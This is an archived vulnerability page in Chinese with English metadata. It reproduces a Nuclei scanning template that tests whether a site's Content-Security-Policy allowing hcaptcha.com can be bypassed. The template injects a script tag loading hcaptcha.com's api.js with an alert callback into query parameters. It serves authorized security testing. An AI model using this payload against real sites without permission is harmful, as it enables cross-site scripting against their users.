---
title: 'hcaptcha-csp-bypass: Content-Security-Policy Bypass - hCaptcha'
cve: ''
severity: 中危
type: ''
vendor: ''
product: hCaptcha
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hcaptcha-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/94rWUOcMvmOOx_6OUOHO5Z5Rv0HGM-NoSuege98alMUScJx_yfYTOU0zE3BuaFHToh7EnHZGKMuFwGoclI6KaIiIUCC25YehSJKAjv7QJg
references:
- https://s4e.io/tools/hcaptcha-js-content-security-policy-bypass-scanner
- https://docs.hcaptcha.com/
- https://stackoverflow.com/questions/64303673/content-security-policy-header-meta-for-hcaptcha-not-working
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://www.youtube.com/watch?v=zTxITHhAqP0
- https://github.com/FlareSolverr/FlareSolverr/issues/128
---

# hcaptcha-csp-bypass: Content-Security-Policy Bypass - hCaptcha

> 数据来源：[BiuPoC](https://poc.biu.life/ti/94rWUOcMvmOOx_6OUOHO5Z5Rv0HGM-NoSuege98alMUScJx_yfYTOU0zE3BuaFHToh7EnHZGKMuFwGoclI6KaIiIUCC25YehSJKAjv7QJg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hCaptcha
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: hcaptcha-csp-bypass

info:
  name: Content-Security-Policy Bypass - hCaptcha
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,hcaptcha,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "hcaptcha.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: hcaptcha_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://hcaptcha.com/1/api.js?onload=alert&render=explicit"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "hcaptcha_csp_xss == true"
# digest: 4b0a0048304602210091a0cb8f83e279ff51969809635de72dfac302d0e9963ba345486d8000c42520022100e41ce130f4282db5fd3cd68dd875ec91bb01c558d76cf343f42a9fefcc53f8f1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hcaptcha-csp-bypass-content-security-policy-bypass-hcaptcha.yaml`](../../pocs/2025/2025_hcaptcha-csp-bypass-content-security-policy-bypass-hcaptcha.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hcaptcha-csp-bypass.yaml
- https://s4e.io/tools/hcaptcha-js-content-security-policy-bypass-scanner
- https://docs.hcaptcha.com/
- https://stackoverflow.com/questions/64303673/content-security-policy-header-meta-for-hcaptcha-not-working
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://www.youtube.com/watch?v=zTxITHhAqP0
- https://github.com/FlareSolverr/FlareSolverr/issues/128
